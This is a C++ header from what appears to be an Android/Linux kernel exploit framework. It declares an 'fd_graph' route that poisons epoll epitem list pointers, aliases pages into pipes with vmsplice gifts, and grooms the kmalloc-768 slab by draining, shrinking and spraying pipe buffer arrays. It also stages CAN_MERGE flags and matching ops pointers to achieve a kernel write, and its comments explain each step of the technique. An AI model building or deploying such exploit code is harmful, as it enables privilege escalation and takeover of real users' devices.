#ifndef FD_GRAPH_ROUTE_H
#define FD_GRAPH_ROUTE_H

#include "memory/payload_builder.h"
#include "profile/model.h"
#include "route/route_status.h"
#include "support/native_resource.hpp"

#include <atomic>
#include <cstdint>
#include <sys/epoll.h>
#include <sys/uio.h>

namespace ghostlock::route::fd_graph {

inline constexpr uint64_t kFdGraphGenmark0 = 0x304b52414d4e4547ULL;
// A1 batch 1: hardcoded default poison delta 0x100 (single variable; 0x108 baseline in gate -15).
inline constexpr uint64_t kFdGraphDefaultPoisonDelta = 0x100ULL;

/* Q2: vmsplice SPLICE_F_GIFT fill helper.
 * Kernel ground truth v6.12 (splice.c:259): vmsplice + SPLICE_F_GIFT aliases
 * caller pages into ring slots with NO copy. Anonymous pages FINE (gup_flags==0,
 * no file/MAP_SHARED needed). Result ops=user_page_pipe_buf_ops, flags=GIFT
 * (CAN_MERGE never set by vmsplice). Steal needs page_count==1 (drop userspace
 * ref); no tmp_page caching (immediate put_page on release).
 * GIFT-flag semantics: post-gift writes will NOT merge per pipe.c:537
 * CAN_MERGE-only rule. Lifetime: page_count/drop-ref rule documented here;
 * steal/drop-ref NOT implemented (Q3 scope). */
inline constexpr unsigned int kFdGraphSpliceFGift = 8U;  // SPLICE_F_GIFT

/* Q2: fd_graph_vmsplice_gift_fill — stage controlled anon pages into reclaim-ring
 * slots via vmsplice(fd, iov, n, SPLICE_F_GIFT).
 * Returns slots gifted (>=0) or -1 on error (errno preserved).
 * Diagnostic-only logging: slots gifted, bytes aliased. Never gates success.
 * Host-testable: iov construction, flag const, invalid-fd/empty guards,
 * gift-semantics predicates (no merge expectation on gift slots). */
[[nodiscard]] int32_t fd_graph_vmsplice_gift_fill(int32_t fd,
                                                  const struct iovec *iov,
                                                  size_t count) noexcept;

/* Q'-W2: Per-delta traversal probe candidates, fllink-relative (reference shape).
 * Reference ground truth (preload.so 0x22155c orr x2, x19, #0x108): the poisoned
 * edge is epitem.fllink (file-items hlist, epitem + 0x50), NOT rdllink. The T6
 * rdllink-relative construction was an edge misplacement (A3 review); the probe
 * never writes the value to kernel objects (diagnostic-only), so this restores
 * the reference shape base | delta in both probe and KNOWN_PAGE paths. */
inline constexpr uint64_t kFdGraphProbeDeltas[3] = {0x100ULL, 0x108ULL, 0x122ULL};
inline constexpr uint32_t kFdGraphProbeDeltaCount = 3;

[[nodiscard]] constexpr uint64_t fd_graph_make_fake_fllink(uint64_t base, uint64_t poison_delta = kFdGraphDefaultPoisonDelta) noexcept {
    return base | poison_delta;
}

/* Q'-W2: fake_rdllink is RETIRED (edge misplacement, see A3 review).
 * Reference shape is fllink-relative (base | delta); the (epitem + 0x18) offset
 * below is kept only so existing callers still compile, and MUST NOT be treated
 * as the poisoned edge. New code MUST use fd_graph_make_fake_fllink. */
[[nodiscard]] constexpr uint64_t fd_graph_make_fake_rdllink(uint64_t epitem_base, uint64_t delta) noexcept {
    return (epitem_base + 0x18) | delta;
}

[[nodiscard]] constexpr bool fd_graph_mode_needs_bit4(
    ghostlock::memory::WriteMode mode) noexcept {
    return mode != ghostlock::memory::WriteMode::Zero;
}

[[nodiscard]] constexpr bool fd_graph_can_merge_set(uint8_t flags_byte) noexcept {
    return (flags_byte & 0x10) != 0;
}

[[nodiscard]] constexpr bool fd_graph_genmark_changed(uint64_t observed) noexcept {
    return observed != kFdGraphGenmark0;
}

/* T6: Generation tracker for marker_changed with tmp_page recycling awareness.
 * Kernel truth v6.12: write() bytes land in buf->PAGE (page content), never the
 * pipe_buffer struct. pipe->tmp_page is a one-deep cache that recycles marker
 * bytes across slots. A re-offered page re-showing the marker must NOT count as
 * fresh reclaim — require generation change BEYOND the tmp_page echo.
 * marker_changed stays diagnostic-only (never success); chain honest zero. */
struct FdGraphGenmarkTracker {
    uint64_t last_generation[68] = {};
    uint32_t last_slot = 0;

    [[nodiscard]] bool check_and_update(const uint64_t *genmark_region, uint32_t slot) noexcept {
        if (!genmark_region || slot >= 68) return false;
        uint64_t current_gen = genmark_region[slot];
        bool changed = (current_gen != kFdGraphGenmark0);
        bool fresh = changed && (current_gen != last_generation[slot]);
        last_generation[slot] = current_gen;
        if (fresh) last_slot = slot;
        return fresh;
    }
};

/* T6: Observe page content at GENMARK0 region (buf->page + offset) for marker change.
 * Reads the 8-byte generation value at genmark_region[slot] where the kernel write
 * actually lands. Returns true only on FRESH generation change (excludes tmp_page echo).
 * Diagnostic-only — never gates success. */
[[nodiscard]] inline bool fd_graph_genmark_changed_at(FdGraphGenmarkTracker &tracker,
                                                      const uint64_t *genmark_region,
                                                      uint32_t slot) noexcept {
    return tracker.check_and_update(genmark_region, slot);
}

[[nodiscard]] constexpr bool fd_graph_round_success(bool zero_mode, bool chain_hit,
                                                    bool bit4) noexcept {
    return zero_mode ? chain_hit : (chain_hit && bit4);
}

[[nodiscard]] constexpr uint64_t fd_graph_table_high(uint64_t page, uint32_t index) noexcept {
    return page + 0x100 + static_cast<uint64_t>(index) * 0x800;
}

[[nodiscard]] constexpr bool fd_graph_cmd_accepted(char reply) noexcept {
    return reply == 'W';
}

[[nodiscard]] constexpr bool fd_graph_enforce_pass(char enforce_byte) noexcept {
    return enforce_byte != '1';
}

/* T6: probe-first fake_fllink re-audit + GENMARK0.
 * fd_graph_epoll_probe: read-only diagnostic probe. Writes 1 byte to ready a pipe
 * target, then epoll_wait(..., 0) to snapshot ready fds. Returns count n.
 * Host-testable on small local epoll (deterministic). Called in execute() after
 * GRAPH_READY; logs n + fd set. Diagnostic-only - never gates success.
 * fd_graph_stage_genmark0: stages 68 copies of kFdGraphGenmark0 at epitem.generation
 * offsets in staging buffer. marker_changed stays diagnostic-only (never success).
 * KNOWN_PAGE log prints base + candidate + selected delta. Probe->selection rule:
 * probe reads ready set; selection picks delta from {0x100, 0x108, 0x122} per
 * rdllink (not fllink) + LIST_POISON2 corrections. */
[[nodiscard]] int32_t fd_graph_epoll_probe(int32_t epfd, int32_t target_fd,
                                           ::epoll_event *events, int32_t max) noexcept;

/* T6: Per-delta epoll_wait traversal probe.
 * Iterates candidate deltas {0x100, 0x108, 0x122}; for each:
 *   - constructs fake_rdllink = epitem_base + 0x18 | delta (rdllink-relative)
 *   - runs read-only epoll_wait(..., 0) on ready pipe target
 *   - captures (n, fd set, errno); logs "EPROBE_DELTA delta=0x%lx n=%d fds=..."
 * Selects delta showing traversal perturbation (fd-set change / anomaly vs
 * unpoisoned baseline n pattern). Logs selected delta to KNOWN_PAGE.
 * Default stays 0x108 unless a delta discriminates.
 * If none discriminate: keeps default + logs NO_DELTA + honest chain 0.
 * Diagnostic-only, never success criterion; no poison writes to kernel objects. */
struct FdGraphDeltaProbeResult {
    uint64_t selected_delta = kFdGraphDefaultPoisonDelta;
    bool discriminated = false;
    int32_t baseline_n = 0;
};

[[nodiscard]] FdGraphDeltaProbeResult fd_graph_probe_deltas(int32_t epfd, int32_t target_fd,
                                                             uint64_t epitem_base,
                                                             ::epoll_event *events, int32_t max) noexcept;

void fd_graph_stage_genmark0(void *staging, size_t size) noexcept;

/* T9: pread64-by-slot PIPE_OBSERVED diagnostic.
 * After the 240-write投递, calls pread64(drain_fd, buf, len, slot_offset) per
 * slot (bounded to kFdGraphPipeObservedSample slots to limit overhead).
 * Logs: "fd_graph: PIPE_OBSERVED slot=%u bytes=%zd" per attempt.
 * OQ1 constraint: pread on pipes returns ESPIPE - handle honestly (log espipe,
 * do NOT count as hit). Result feeds chain_hit/bit4 diagnostics ONLY (never
 * success criterion). Host-testable: formatting/parsing logic unit-tested;
 * syscall path device-guarded (skipped when drain_fds[0] < 0). */
struct FdGraphPipeObservedResult {
    uint32_t slots_attempted = 0;
    uint32_t slots_espipe = 0;
    uint32_t slots_read_ok = 0;
    uint32_t chain_hit = 0;
    uint32_t bit4_hit = 0;
};

[[nodiscard]] FdGraphPipeObservedResult fd_graph_pipe_observed_diagnostic(
    const int32_t *drain_fds, uint32_t slot_count, uint8_t *buf, size_t buf_len,
    uint64_t slot_offset) noexcept;

inline constexpr uint32_t kFdGraphPipeObservedSample = 32;

/* Decoy unlink: EPOLL_CTL_DEL on the decoy epoll pair after trigger/write phase,
 * before epoll-fd teardown. Logs: fd_graph: decoy_unlink child=%d base=%d rc=%d errno=%d
 * rc!=0 is diagnostic-only (never success, never abort). Host-testable: arg validation,
 * log format. Syscall path device-guarded (epoll_ctl on real epfd). */
[[nodiscard]] int32_t fd_graph_decoy_unlink(int32_t epfd, int32_t target_fd) noexcept;

/* T7: CAN_MERGE bit4 + ops->release-match data construction.
 * Stages merge payload into userspace staging buffer for each pipe slot.
 * Slot stride is 0x80 bytes. GENMARK0 region at 0xa8..0x2c8 (68 copies of
 * kFdGraphGenmark0) is skipped — never overwritten.
 * For each non-overlapping slot:
 *   (a) Sets bit4 (0x10) at flags@0x18 within the slot+0x166 kernel-readback
 *       window (i.e., at slot_base + 0x17e).
 *   (b) Writes ops pointer word at slot_base + 0x176 carrying the MATCHED
 *       ops->release identity consistent with ring-head expectation.
 *       pipe_buf_merge rule: the ops->release function pointer must match the
 *       ring head's expected release identity; kernel validates this before
 *       merging buffers. We stage the expected value; kernel writeback will
 *       overwrite if the race succeeds.
 * PURE DATA CONSTRUCTION in userspace staging; NO kernel writes performed here.
 * bit4_hit remains diagnostic-only (chain stays honest zero).
 * REDLINE: staging self-readback is NOT success evidence — readback-plan
 * explicitly forbids treating staged data as proof of kernel write.
 * Host-testable: per-slot bit4 at readback window; ops-match equality;
 * GENMARK0 region unmodified; boundary: 0 slots/null/undersize/exact-fit. */
void fd_graph_stage_merge_payload(void *staging, size_t size, uint32_t slots) noexcept;

/* Q3: Shrink-spray ordering for fd_graph reclaim.
 * Kernel ground truth v6.12 (pipe.c:pipe_resize_ring):
 *   - Frees ONLY the old pipe->bufs array (16 slots x 40B = 640B => kmalloc-768,
 *     slab-merge caveat: kmalloc-768 may merge with kmalloc-1k on some configs).
 *   - NEW-BEFORE-FREE (kcalloc before kfree) so the same resize call can NEVER
 *     reoccupy its own freed chunk.
 *   - Shrink REJECTED with EBUSY unless pipe_occupancy <= nr_slots (drain first).
 *   - Floor: 1 slot minimum (cannot shrink to 0).
 *   - Surviving descriptors memcpy re-based: head=n, tail=0.
 * Ordering (ADDITIVE, preserves R1 wiring + Q2 gift):
 *   (1) Drain-first: fully drain reclaim pipes (read until head==tail) BEFORE
 *       any shrink, else expect EBUSY — log drain_ok per pipe.
 *   (2) Shrink reclaim ring (F_SETPIPE_SZ down) to free the 640B array.
 *   (3) Spray same-size 640B reoccupier (kcalloc-equivalent: 16x40B controlled
 *       structs, GENMARK0-marked pages) so the NEXT 640-class alloc lands the
 *       freed chunk.
 *   (4) Q1 tracker observes page content for marker_changed=1 (reclaim PROVEN —
 *       still diagnostic-only, never success; chain honest).
 * Log lines: shrink_ok/ebusy/spray_ok/marker.
 * No steal/drop-ref, no trigger/enforce/lifecycle/probe/delta/payload edits. */

// Q3: Pipe buf slot size (struct pipe_buffer = 40 bytes on v6.12 arm64).
inline constexpr uint32_t kFdGraphPipeBufSlotSize = 40U;
// Q3: Reclaim ring slot count (16 slots => 16 * 40 = 640 bytes).
inline constexpr uint32_t kFdGraphReclaimSlots = 16U;
// Q3: Reclaim ring array size (640 bytes => kmalloc-768 class, slab-merge caveat).
inline constexpr uint32_t kFdGraphReclaimArraySize = kFdGraphReclaimSlots * kFdGraphPipeBufSlotSize;
// Q3: Shrink target size in bytes (1 slot = 40 bytes, but F_SETPIPE_SZ takes
// pipe capacity in bytes; kernel rounds up to page multiples. We target the
// smallest size that forces the 16-slot array free: 1 slot worth).
inline constexpr uint32_t kFdGraphShrinkTargetBytes = 4096U;  // 1 page, forces 1-slot ring

// Q3: Drain result per pipe.
struct FdGraphDrainResult {
    uint32_t pipes_drained = 0;
    uint32_t pipes_ebusy = 0;
    uint32_t total_bytes_read = 0;
};

// Q3: Shrink result per pipe.
struct FdGraphShrinkResult {
    uint32_t pipes_shrunk = 0;
    uint32_t pipes_ebusy = 0;
    uint32_t pipes_error = 0;
};

// Q3: Spray result (reoccupier allocation).
struct FdGraphSprayResult {
    uint32_t chunks_allocated = 0;
    uint32_t chunks_failed = 0;
};

// Q3: Spray pipe-handle tracking (kernel allocations, not mmap).
// Each spray chunk is a pipe whose bufs array (640B) is the reoccupier.
// Q'-W3: we track the pipe WRITE-FD handles (int), NEVER page addresses —
// the old void* page_addr stored fd numbers as pointers (type confusion;
// dereference would be an illegal access). No observer dereferences these.
struct FdGraphSprayPage {
    int32_t pipe_fd = -1;         // write-fd handle of the spray pipe (empty = -1)
    uint32_t chunk_index = 0;    // which spray chunk this handle belongs to
};
inline constexpr uint32_t kFdGraphMaxSprayPages = 64;  // max pages we track

// Q3: Drain reclaim pipes fully (read until head==tail) before shrink.
// Returns per-pipe drain_ok count. Host-testable: arg validation, log format.
// Syscall path device-guarded (skipped when reclaim_fds[0] < 0).
[[nodiscard]] FdGraphDrainResult fd_graph_drain_reclaim_pipes(
    const int32_t *reclaim_fds, uint32_t slot_count) noexcept;

// Q3: Shrink reclaim ring via F_SETPIPE_SZ to free the 640B pipe->bufs array.
// Kernel v6.12: NEW-BEFORE-FREE (kcalloc before kfree), EBUSY if occupancy > nr_slots.
// Returns per-pipe shrink_ok/ebusy/error counts. Host-testable: arg validation,
// size-class math (640B = 16*40), EBUSY predicate. Syscall path device-guarded.
[[nodiscard]] FdGraphShrinkResult fd_graph_shrink_reclaim_ring(
    const int32_t *reclaim_fds, uint32_t slot_count,
    uint32_t target_bytes) noexcept;

// Q3: Spray 640B reoccupier chunks (kcalloc-equivalent: 16x40B controlled
// structs, GENMARK0-marked pages) to land on freed pipe->bufs array.
// MMAP VERSION (host tests): allocates anonymous pages via mmap.
// Returns chunks_allocated/failed. Host-testable: allocation math (640B),
// GENMARK0 staging, bounds. Syscall path device-guarded (mmap on Android).
[[nodiscard]] FdGraphSprayResult fd_graph_spray_reoccupier(
    uint32_t chunk_count, uint32_t chunk_size) noexcept;

// Q3: Spray 640B reoccupier chunks via KERNEL ALLOCATIONS (pipe/fcntl), not mmap.
// Creates pipes, expands to 128K (16 slots * 40B = 640B bufs array in kmalloc-768),
// shrinks to 4K (frees 640B), expands to 128K (re-allocates 640B, may land on freed chunk).
// Populates spray_pages[] with pipe write-fd handles (Q'-W3: int handles, not pointers).
// Host-testable: allocation math (640B = 16*40), pipe resize sequence.
// Syscall path device-guarded (pipe/fcntl on Android).
[[nodiscard]] FdGraphSprayResult fd_graph_spray_reoccupier_kernel(
    uint32_t chunk_count, uint32_t chunk_size,
    FdGraphSprayPage *spray_pages, uint32_t max_pages,
    uint32_t *out_page_count) noexcept;

// Q3: Observe reoccupier pages for GENMARK0 marker change (marker_changed=1).
// Reads page content at GENMARK0 offsets; returns true if ANY page shows
// generation change BEYOND tmp_page echo (fresh reclaim PROVEN).
// Diagnostic-only — never gates success; chain honest zero.
// Host-testable: marker change predicate, tmp_page-echo exclusion.
[[nodiscard]] bool fd_graph_observe_reoccupier_marker(
    const void *reoccupier_base, uint32_t chunk_count,
    uint32_t chunk_size, uint32_t genmark_offset) noexcept;

/* Q4: Slab reclaim diagnostic probe via /proc/slabinfo.
 * Parses /proc/slabinfo for the 640B class (exact "kmalloc-768" first,
 * fallback: any slab line with objsize field == 640).
 * Returns struct {found, active_objects} where active_objects is the
 * active_objs field (2nd field after name per "slabinfo - version:" header).
 * Missing/unreadable file => found=false (graceful, log UNAVAILABLE, never abort).
 * Pure read-only /proc reads + string parsing; no kernel writes; no new syscalls
 * beyond open/read/close. Diagnostic-only — never gates success; chain honest.
 * Host-testable: canned slabinfo vectors (exact-768 hit, 640-objsize fallback,
 * missing-file, malformed-line, empty-file), zero syscalls. */
struct FdGraphSlabReclaimProbeResult {
    bool found = false;
    uint32_t active_objects = 0;
};

[[nodiscard]] FdGraphSlabReclaimProbeResult fd_graph_slab_reclaim_probe() noexcept;

// Internal: parse slabinfo from a string buffer (for host testing, zero syscalls).
// Returns same result struct. Does not log.
[[nodiscard]] FdGraphSlabReclaimProbeResult fd_graph_slab_reclaim_probe_parse(
    const char *slabinfo_data, size_t len) noexcept;

class FdGraphRoute final {
public:
    FdGraphRoute(const ghostlock::memory::WriteRequest *route_request,
                 const ghostlock::profile::TargetProfile &profile_value,
                 ghostlock::profile::FdGraphLayout route_layout) noexcept;

    ~FdGraphRoute() noexcept = default;

    FdGraphRoute(const FdGraphRoute &) = delete;
    FdGraphRoute &operator=(const FdGraphRoute &) = delete;

FdGraphRoute(FdGraphRoute &&other) noexcept
        : request(other.request),
          profile(other.profile),
          layout(other.layout),
          epoll_fd(std::move(other.epoll_fd)),
          pipe_read(std::move(other.pipe_read)),
          pipe_write(std::move(other.pipe_write)),
          consumer_thread(std::move(other.consumer_thread)),
          pipe_worker(std::move(other.pipe_worker)),
          epoll_fds(std::move(other.epoll_fds)),
          reclaim_fds(std::move(other.reclaim_fds)),
          drain_fds(std::move(other.drain_fds)),
          reclaim_table(std::move(other.reclaim_table)),
          drain_table(std::move(other.drain_table)),
          staging_buffer(std::move(other.staging_buffer)),
          consumer_stuck(other.consumer_stuck),
          calls(other.calls),
          successes(other.successes),
          reclaim_hits(other.reclaim_hits),
          chain_hits(other.chain_hits),
          bit4_hits(other.bit4_hits),
          round(other.round),
          genmark_tracker(other.genmark_tracker),
          spray_pages{},
          spray_page_count(other.spray_page_count),
          stop_consumer(false),
          status(other.status) {
        // Copy spray_pages array
        for (uint32_t i = 0; i < other.spray_page_count && i < kFdGraphMaxSprayPages; i++) {
            spray_pages[i] = other.spray_pages[i];
        }
        other.stop_consumer.store(false, std::memory_order_relaxed);
    }

    [[nodiscard]] int32_t prepare() noexcept;

    [[nodiscard]] ghostlock::route::RouteStatus execute() noexcept;

    void disarm() noexcept;

    void destroy() noexcept;

    [[nodiscard]] int32_t fail(int32_t step, int32_t error_number) noexcept;

    const ghostlock::memory::WriteRequest *request = nullptr;
    const ghostlock::profile::TargetProfile &profile;
    ghostlock::profile::FdGraphLayout layout{};
    ghostlock::support::UniqueFd epoll_fd;
    ghostlock::support::UniqueFd pipe_read;
    ghostlock::support::UniqueFd pipe_write;
    ghostlock::support::PthreadOwner consumer_thread;
    ghostlock::support::PthreadOwner pipe_worker;
    ghostlock::support::BulkFdOwner epoll_fds;
    ghostlock::support::BulkFdArrayOwner reclaim_fds;
    ghostlock::support::BulkFdArrayOwner drain_fds;
    ghostlock::support::MappedRegion reclaim_table;
    ghostlock::support::MappedRegion drain_table;
    ghostlock::support::MappedRegion staging_buffer;
    int32_t consumer_stuck = 0;
    int32_t calls = 0;
    int32_t successes = 0;
    uint32_t reclaim_hits = 0;
    uint32_t chain_hits = 0;
    uint32_t bit4_hits = 0;
    uint32_t round = 0;
    ghostlock::route::fd_graph::FdGraphGenmarkTracker genmark_tracker{};
    // Q3: Spray page tracking for genmark observation (kernel allocations via pipe/fcntl).
    ghostlock::route::fd_graph::FdGraphSprayPage spray_pages[kFdGraphMaxSprayPages]{};
    uint32_t spray_page_count = 0;
    std::atomic<bool> stop_consumer{false};
    ghostlock::route::RouteStatus status{};

private:
    void retain_for_process_lifetime() noexcept;
};

// Entry point called by FdGraphPolicy::run()
ghostlock::route::RouteStatus do_fd_graph_fake_lock_route(const ghostlock::memory::WriteRequest *request);

} // namespace ghostlock::route::fd_graph

#endif